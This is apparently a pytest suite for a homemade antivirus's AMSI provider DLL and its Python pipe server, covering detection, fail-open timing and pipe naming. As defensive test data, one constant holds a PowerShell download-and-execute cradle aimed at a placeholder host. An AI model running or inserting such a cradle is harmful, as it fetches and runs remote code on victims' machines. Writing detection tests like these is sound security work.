"""Fase 13: la DLL en C++ (MikaelAmsi.dll) contra el servidor de Python, de punta a punta.

``amsi_harness.exe`` carga la DLL igual que lo haría Windows (amsi.dll) y le pasa el
contenido por la entrada estándar. No hace falta registrar nada en el sistema ni ser
administrador, y Defender no interviene (no hay PowerShell de por medio).

Se ejecuta para 64 y 32 bits; cada arquitectura se omite si no está compilada
(``native\\amsi\\build.ps1``).
"""

from __future__ import annotations

import os
import subprocess
import time
import uuid
from collections.abc import Iterator
from pathlib import Path

import pytest

from engine.detection import DetectionEngine
from protection.amsi_protocol import MAX_CONTENT_BYTES, PIPE_PREFIX, AmsiAction, AmsiRequest
from protection.amsi_server import AmsiServer, RequestHandler
from protection.handler import ResponsePolicy, ThreatAction, ThreatEvent, ThreatHandler
from protection.realtime import RealtimeConfig, RealtimeProtection
from tests.conftest import EICAR_BYTES

NATIVE_OUT = Path(__file__).resolve().parent.parent / "native" / "amsi" / "out"
AMSI_RESULT_NOT_DETECTED = 1
AMSI_RESULT_DETECTED = 32768
CLASS_E_CLASSNOTAVAILABLE = "0x80040111"
CRADLE = b"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')"


def _built(arch: str) -> bool:
    return (NATIVE_OUT / arch / "MikaelAmsi.dll").is_file() and (
        NATIVE_OUT / arch / "amsi_harness.exe"
    ).is_file()


@pytest.fixture(
    params=[
        pytest.param(arch, marks=pytest.mark.skipif(not _built(arch), reason="DLL sin compilar"))
        for arch in ("x64", "x86")
    ]
)
def arch(request: pytest.FixtureRequest) -> str:
    return str(request.param)


@pytest.fixture
def pipe_name() -> str:
    return f"{PIPE_PREFIX}Test.{uuid.uuid4().hex}"


def harness(arch: str, content: bytes, pipe: str | None, *options: str) -> dict[str, str]:
    folder = NATIVE_OUT / arch
    env = {k: v for k, v in os.environ.items() if k != "MIKAEL_AMSI_PIPE"}
    if pipe is not None:
        env["MIKAEL_AMSI_PIPE"] = pipe
    result = subprocess.run(
        [str(folder / "amsi_harness.exe"), str(folder / "MikaelAmsi.dll"), *options],
        input=content,
        capture_output=True,
        env=env,
        timeout=60,
        check=False,
    )
    assert result.returncode == 0, result.stderr.decode(errors="replace")
    lines = result.stdout.decode().splitlines()
    return dict(line.split("=", 1) for line in lines if "=" in line)


@pytest.fixture
def events() -> list[ThreatEvent]:
    return []


def _scripts_only(pipe_name: str) -> RealtimeConfig:
    return RealtimeConfig(
        watch_files=False, watch_processes=False, watch_scripts=True, amsi_pipe_name=pipe_name
    )


@pytest.fixture
def protection(
    rt_engine: DetectionEngine, events: list[ThreatEvent], pipe_name: str
) -> Iterator[RealtimeProtection]:
    handler = ThreatHandler(rt_engine, on_event=events.append)
    with RealtimeProtection(handler, _scripts_only(pipe_name)) as running:
        yield running


def _server(decide: RequestHandler, name: str) -> AmsiServer:
    server = AmsiServer(decide, pipe_name=name)
    server.start()
    return server


def test_com_contract(arch: str) -> None:
    out = harness(arch, b"hola", None)
    assert out["bad_clsid"] == CLASS_E_CLASSNOTAVAILABLE  # otro CLSID: rechazado
    assert out["busy_while_alive"] == "yes"  # no se descarga con un objeto vivo
    assert out["display"] == "Mikael Antivirus"
    assert out["scan_hr"] == "0x00000000"
    assert out["unload"] == "ok"  # al liberar todo, Windows puede descargarla


def test_eicar_from_powershell_is_blocked(
    arch: str, protection: RealtimeProtection, pipe_name: str, events: list[ThreatEvent]
) -> None:
    options = ("--utf16", "--app", "PowerShell_C:\\pwsh.exe_7.4", "--name", "C:\\x\\prueba.ps1")
    out = harness(arch, EICAR_BYTES, pipe_name, *options)
    assert int(out["result"]) == AMSI_RESULT_DETECTED
    assert len(events) == 1
    event = events[0]
    assert event.actions == (ThreatAction.BLOCKED,)
    assert event.path == "C:\\x\\prueba.ps1"
    assert event.process_name == "amsi_harness.exe"  # PID real del cliente de la tubería


def test_content_read_with_read_method(
    arch: str, protection: RealtimeProtection, pipe_name: str
) -> None:
    out = harness(arch, EICAR_BYTES, pipe_name, "--utf16", "--no-address")
    assert int(out["result"]) == AMSI_RESULT_DETECTED


def test_clean_and_suspicious_scripts_run(
    arch: str, protection: RealtimeProtection, pipe_name: str, events: list[ThreatEvent]
) -> None:
    clean = harness(arch, b"Get-Date", pipe_name, "--utf16")
    assert int(clean["result"]) == AMSI_RESULT_NOT_DETECTED
    assert events == []
    # Lo sospechoso NO se bloquea (solo se avisa): así se decidió para esta fase.
    out = harness(arch, CRADLE, pipe_name, "--utf16")
    assert int(out["result"]) == AMSI_RESULT_NOT_DETECTED
    assert [e.actions for e in events] == [(ThreatAction.REPORTED,)]


def test_report_only_never_blocks(rt_engine: DetectionEngine, arch: str, pipe_name: str) -> None:
    handler = ThreatHandler(rt_engine, policy=ResponsePolicy(block_malicious_scripts=False))
    with RealtimeProtection(handler, _scripts_only(pipe_name)):
        out = harness(arch, EICAR_BYTES, pipe_name, "--utf16")
    assert int(out["result"]) == AMSI_RESULT_NOT_DETECTED


def test_fail_open_without_server(arch: str, pipe_name: str) -> None:
    out = harness(arch, EICAR_BYTES, pipe_name, "--utf16")
    assert int(out["result"]) == AMSI_RESULT_NOT_DETECTED  # app cerrada: no se bloquea
    assert float(out["elapsed_ms"]) < 300  # y sin hacer esperar al usuario


def test_fail_open_when_the_app_hangs(arch: str, pipe_name: str) -> None:
    def hung(_request: AmsiRequest, _pid: int | None) -> AmsiAction:
        time.sleep(3.5)
        return AmsiAction.BLOCK

    server = _server(hung, pipe_name)
    try:
        out = harness(arch, b"algo", pipe_name)
    finally:
        server.stop()
    assert int(out["result"]) == AMSI_RESULT_NOT_DETECTED
    assert 1500 < float(out["elapsed_ms"]) < 3200  # límite de 2 s de la DLL


def test_pipe_override_must_stay_in_our_namespace(arch: str) -> None:
    foreign = f"\\\\.\\pipe\\OtroPrograma.{uuid.uuid4().hex}"
    server = _server(lambda _r, _p: AmsiAction.BLOCK, foreign)
    try:
        out = harness(arch, b"algo", foreign)
    finally:
        server.stop()
    assert int(out["result"]) == AMSI_RESULT_NOT_DETECTED  # la DLL ni lo intentó
    assert server.requests == 0


def test_empty_and_oversized_content(arch: str, pipe_name: str) -> None:
    received: list[AmsiRequest] = []

    def record(request: AmsiRequest, _pid: int | None) -> AmsiAction:
        received.append(request)
        return AmsiAction.ALLOW

    server = _server(record, pipe_name)
    try:
        harness(arch, b"", pipe_name)  # vacío: la DLL no pregunta
        harness(arch, b"A" * (MAX_CONTENT_BYTES + 1000), pipe_name, "--app", "Grande")
    finally:
        server.stop()
    assert len(received) == 1
    assert received[0].app_name == "Grande"
    assert len(received[0].content) == MAX_CONTENT_BYTES
    assert received[0].truncated
